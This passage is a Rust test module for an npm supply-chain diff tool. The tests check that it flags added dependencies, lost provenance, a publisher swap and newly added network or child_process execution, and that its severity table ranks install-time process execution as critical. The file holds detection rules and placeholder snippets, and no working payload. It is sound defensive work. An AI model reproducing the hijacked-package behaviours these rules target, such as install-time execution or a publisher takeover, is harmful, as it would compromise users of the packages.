                "optionalDependencies":{"sneaky":"0.0.1"},"peerDependencies":{"peer":"*"}}"#,
            None,
        );
        assert_eq!(
            rules(&diff_npm(&old, &new)),
            vec![
                "MEDIUM npm.dependency.added",
                "MEDIUM npm.dependency.added",
                "INFO npm.dependency.changed",
                "INFO npm.dependency.removed",
            ]
        );
        let added: Vec<_> = diff_npm(&old, &new)
            .findings
            .into_iter()
            .filter(|f| f.rule == "npm.dependency.added")
            .map(|f| f.snippet.unwrap())
            .collect();
        assert_eq!(
            added,
            vec![
                r#"peerDependencies: "peer": "*""#,
                r#"optionalDependencies: "sneaky": "0.0.1""#
            ]
        );
    }

    #[test]
    fn provenance_dropped_and_publisher_changed() {
        let m = r#"{"name":"a","version":"1.0.0"}"#;
        let attested = RegistryInfo {
            publisher: Some("alice".into()),
            provenance: true,
        };
        let stolen = RegistryInfo {
            publisher: Some("mallory".into()),
            provenance: false,
        };
        let r = diff_npm(&pkg(m, Some(attested.clone())), &pkg(m, Some(stolen)));
        assert_eq!(
            rules(&r),
            vec![
                "HIGH npm.provenance.dropped",
                "MEDIUM npm.publisher.changed"
            ]
        );
        assert!(
            r.findings[1]
                .message
                .contains("`mallory` (previous version: `alice`)")
        );
        // Same publisher, same provenance: nothing.
        let r = diff_npm(&pkg(m, Some(attested.clone())), &pkg(m, Some(attested)));
        assert!(r.findings.is_empty());
        // A local directory has no registry facts: nothing to compare.
        let r = diff_npm(&pkg(m, None), &pkg(m, None));
        assert!(r.findings.is_empty());
    }

    #[test]
    fn same_module_swaps_are_not_new() {
        let analyze = |src: &str| {
            let mut tree = FileTree::new();
            tree.insert(
                "package.json",
                br#"{"name": "w", "version": "1.0.0"}"#.to_vec(),
            );
            tree.insert("index.js", src.as_bytes().to_vec());
            analyze_npm(&tree).unwrap()
        };
        let summary = |old: &str, new: &str| -> Vec<String> {
            diff_npm(&analyze(old), &analyze(new))
                .findings
                .iter()
                .map(|f| format!("{} {} {}", f.severity.label(), f.rule, f.message))
                .collect()
        };
        // ws 8.2.3 -> 8.17.1: `https.get` became `https.request`.
        assert_eq!(
            summary(
                "const https = require('https'); https.get(u);",
                "const https = require('https'); https.request(u);"
            ),
            [
                "INFO behavior.changed.net.outbound Now calls https.request where the old version \
              called https.get; it already makes network requests"
            ]
        );
        // Another module, a global, or computed access is still new.
        let new_module = summary(
            "const https = require('https'); https.get(u);",
            "const http = require('http'); http.get(u);",
        );
        assert!(
            new_module[0].starts_with("HIGH behavior.added.net.outbound"),
            "{new_module:?}"
        );
        let computed = summary(
            "const cp = require('child_process'); cp.exec(c);",
            "const cp = require('child_process'); cp[name](c);",
        );
        assert!(
            computed[0].starts_with("HIGH behavior.added.exec.process"),
            "{computed:?}"
        );
        let global = summary(
            "const https = require('https'); https.get(u);",
            "const https = require('https'); https.get(u); fetch(u);",
        );
        assert!(
            global[0].starts_with("HIGH behavior.added.net.outbound"),
            "{global:?}"
        );
        // Only when the module was already used at the same or a more automatic tier.
        let mut tree = FileTree::new();
        tree.insert(
            "package.json",
            br#"{"name": "w", "version": "1.0.0", "main": "index.js"}"#.to_vec(),
        );
        tree.insert("index.js", b"module.exports = 1;".to_vec());
        tree.insert("lib.js", b"require('https').get(u);".to_vec());
        let old = analyze_npm(&tree).unwrap();
        tree.insert("index.js", b"require('https').request(u);".to_vec());
        let new = analyze_npm(&tree).unwrap();
        let r = diff_npm(&old, &new);
        assert!(
            r.findings
                .iter()
                .any(|f| f.rule == "behavior.added.net.outbound" && f.severity == Severity::High),
            "{:#?}",
            r.findings
        );
    }

    #[test]
    fn severity_table() {
        assert_eq!(
            severity_for(Capability::ExecProcess, Tier::Install),
            Severity::Critical
        );
        assert_eq!(
            severity_for(Capability::NetHost, Tier::Call),
            Severity::Info
        );
        assert_eq!(
            severity_for(Capability::CodeObfuscated, Tier::Call),
            Severity::High
        );
        assert_eq!(
            severity_for(Capability::ExecProcess, Tier::Call),
            Severity::Medium
        );
    }
}
